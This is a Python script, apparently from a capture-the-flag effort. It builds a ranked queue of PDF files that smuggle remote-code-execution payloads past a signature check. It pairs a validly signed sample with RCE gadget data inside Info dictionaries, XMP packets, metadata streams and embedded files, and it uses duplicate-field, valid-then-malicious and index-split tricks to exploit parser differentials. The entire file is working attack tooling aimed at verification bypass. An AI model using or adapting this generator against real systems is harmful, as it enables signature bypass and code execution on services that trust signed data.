#!/usr/bin/env python3
"""Build a compact queue for PDF Info/XMP/metadata-stream parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
import zlib
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-pdf-metadata-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def pdf_name(name: str) -> bytes:
    return b"/" + re.sub(r"[^A-Za-z0-9_.-]+", "_", name).encode("ascii")


def pdf_string(value: bytes) -> bytes:
    escaped = value.replace(b"\\", b"\\\\").replace(b"(", b"\\(").replace(b")", b"\\)").replace(b"\r", b"\\r").replace(b"\n", b"\\n")
    return b"(" + escaped + b")"


def xml_escape(value: bytes) -> bytes:
    return value.replace(b"&", b"&amp;").replace(b"<", b"&lt;").replace(b">", b"&gt;").replace(b'"', b"&quot;")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    if value_mode == "lines":
        return b"\n".join(name.encode("ascii") + b"=" + value for name, value in fields)
    if value_mode == "semicolon":
        return b";".join(name.encode("ascii") + b":" + value for name, value in fields)
    if value_mode == "xml":
        return b"".join(b"<c:" + name.encode("ascii") + b">" + xml_escape(value) + b"</c:" + name.encode("ascii") + b">" for name, value in fields)
    raise ValueError(f"unknown PDF value mode {value_mode}")


def info_dict(fields: list[tuple[str, bytes]]) -> bytes:
    entries = [b"/Producer " + pdf_string(b"cucumber-farm")]
    entries.extend(pdf_name(name) + b" " + pdf_string(value) for name, value in fields)
    return b"<< " + b" ".join(entries) + b" >>"


def stream_obj(data: bytes, flate: bool = False, subtype: bytes = b"/XML") -> bytes:
    raw = zlib.compress(data) if flate else data
    filter_part = b" /Filter /FlateDecode" if flate else b""
    return b"<< /Type /Metadata /Subtype " + subtype + b" /Length " + str(len(raw)).encode("ascii") + filter_part + b" >>\nstream\n" + raw + b"\nendstream"


def embedded_stream_obj(data: bytes, flate: bool = False) -> bytes:
    raw = zlib.compress(data) if flate else data
    filter_part = b" /Filter /FlateDecode" if flate else b""
    return b"<< /Type /EmbeddedFile /Subtype /text#2Fplain /Length " + str(len(raw)).encode("ascii") + filter_part + b" >>\nstream\n" + raw + b"\nendstream"


def xmp_packet(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    body = fields_text(fields, value_mode)
    if value_mode != "xml":
        body = b"<c:record>" + xml_escape(body) + b"</c:record>"
    return (
        b'<?xpacket begin=" "?><x:xmpmeta xmlns:x="adobe:ns:meta/" '
        b'xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#" '
        b'xmlns:c="https://chal3.teagod.tech/cucumber"><rdf:RDF><rdf:Description>'
        + body
        + b"</rdf:Description></rdf:RDF></x:xmpmeta><?xpacket end=\"w\"?>"
    )


def build_pdf(objects: list[tuple[int, bytes]], trailer_extra: bytes) -> bytes:
    max_obj = max(num for num, _ in objects)
    bodies = {num: body for num, body in objects}
    out = b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n"
    offsets: dict[int, int] = {}
    for num in range(1, max_obj + 1):
        body = bodies[num]
        offsets[num] = len(out)
        out += f"{num} 0 obj\n".encode("ascii") + body + b"\nendobj\n"
    xref_at = len(out)
    out += f"xref\n0 {max_obj + 1}\n0000000000 65535 f \n".encode("ascii")
    for num in range(1, max_obj + 1):
        out += f"{offsets[num]:010d} 00000 n \n".encode("ascii")
    out += b"trailer\n<< /Size " + str(max_obj + 1).encode("ascii") + b" /Root 1 0 R " + trailer_extra + b" >>\n"
    out += b"startxref\n" + str(xref_at).encode("ascii") + b"\n%%EOF\n"
    return out


def base_page_objects(catalog_extra: bytes = b"") -> list[tuple[int, bytes]]:
    return [
        (1, b"<< /Type /Catalog /Pages 2 0 R " + catalog_extra + b" >>"),
        (2, b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>"),
        (3, b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 1 1] >>"),
    ]


def make_pdf(pdf_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    if pdf_kind == "info_dict":
        fields = [field for group in groups for field in group]
        objects = base_page_objects() + [(4, info_dict(fields))]
        return build_pdf(objects, b"/Info 4 0 R")
    if pdf_kind == "info_objects":
        group0 = groups[0] if groups else []
        group1 = groups[-1] if groups else []
        objects = base_page_objects() + [(4, info_dict(group0)), (5, info_dict(group1))]
        return build_pdf(objects, b"/Info 5 0 R")
    if pdf_kind in {"xmp_metadata", "raw_metadata_stream", "flate_metadata_stream"}:
        fields = [field for group in groups for field in group]
        if pdf_kind == "xmp_metadata":
            data = xmp_packet(fields, value_mode)
            stream = stream_obj(data, flate=False, subtype=b"/XML")
        elif pdf_kind == "raw_metadata_stream":
            stream = stream_obj(fields_text(fields, value_mode), flate=False, subtype=b"/Text")
        else:
            stream = stream_obj(fields_text(fields, value_mode), flate=True, subtype=b"/Text")
        objects = base_page_objects(b"/Metadata 5 0 R") + [(4, info_dict([("ProducerNote", b"valid-info")])) , (5, stream)]
        return build_pdf(objects, b"/Info 4 0 R")
    if pdf_kind in {"embedded_file", "flate_embedded_file"}:
        fields = [field for group in groups for field in group]
        stream = embedded_stream_obj(fields_text(fields, value_mode), flate=(pdf_kind == "flate_embedded_file"))
        filespec = b"<< /Type /Filespec /F (cucumber-save.txt) /EF << /F 5 0 R >> >>"
        names = b"<< /EmbeddedFiles << /Names [(cucumber-save.txt) 6 0 R] >> >>"
        objects = base_page_objects(b"/Names 7 0 R") + [(4, info_dict([("ProducerNote", b"valid-info")])), (5, stream), (6, filespec), (7, names)]
        return build_pdf(objects, b"/Info 4 0 R")
    raise ValueError(f"unknown PDF kind {pdf_kind}")


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    pdf_kind = str(rec.get("pdf_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if pdf_kind in {"xmp_metadata", "flate_metadata_stream", "info_objects"}:
        value += 18
    if value_mode in {"xml", "lines"}:
        value += 8
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"pdf_kind:{rec.get('pdf_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(
    rows: list[tuple[str, str, str, str, bytes]],
    pattern: str,
    fieldset: str,
    pdf_kind: str,
    value_mode: str,
    groups: list[list[tuple[str, bytes]]],
) -> None:
    rows.append((pattern, fieldset, pdf_kind, value_mode, make_pdf(pdf_kind, groups, value_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    pdf_kinds = ["info_dict", "info_objects", "xmp_metadata", "raw_metadata_stream", "flate_metadata_stream", "embedded_file", "flate_embedded_file"]
    value_modes = ["lines", "semicolon", "xml"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, bytes]] = []
    for pdf_kind in pdf_kinds:
        for value_mode in value_modes:
            for fieldset, payload_key, digest_key in fieldsets:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                add_row(rows, "pdf_valid_then_rce_groups", fieldset, pdf_kind, value_mode, [valid_fields, rce_fields])
                add_row(rows, "pdf_rce_then_valid_groups", fieldset, pdf_kind, value_mode, [rce_fields, valid_fields])
                add_row(rows, "pdf_duplicate_fields_valid_then_rce", fieldset, pdf_kind, value_mode, [[*valid_fields, *rce_fields]])
                add_row(
                    rows,
                    "pdf_active_next_split",
                    fieldset,
                    pdf_kind,
                    value_mode,
                    [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest), ("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                )
                add_row(
                    rows,
                    "pdf_index_one_split",
                    fieldset,
                    pdf_kind,
                    value_mode,
                    [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest), (payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                )
            add_row(rows, "pdf_full_inner_valid_then_rce_groups", "inner", pdf_kind, value_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
            add_row(rows, "pdf_full_inner_duplicate_valid_then_rce", "inner", pdf_kind, value_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
            add_row(rows, "pdf_full_inner_active_next", "inner", pdf_kind, value_mode, [[("CurrentInner", valid_inner), ("NextInner", rce_inner), ("Active", b"next")]])
            add_row(rows, "pdf_full_inner_index_one", "inner", pdf_kind, value_mode, [[("Inner0", valid_inner), ("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, pdf_kind, value_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_pdf_meta_{pattern_name}_{fieldset}_{pdf_kind}_{value_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_pdf_metadata",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "pdf_kind": pdf_kind,
                    "value_mode": value_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in PDF Info/XMP/metadata streams to target object parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_pdf_metadata_rank"] = idx
        rec["inner_pdf_metadata_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "pdf_kinds": {}, "value_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("pdf_kinds", str(rec.get("pdf_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
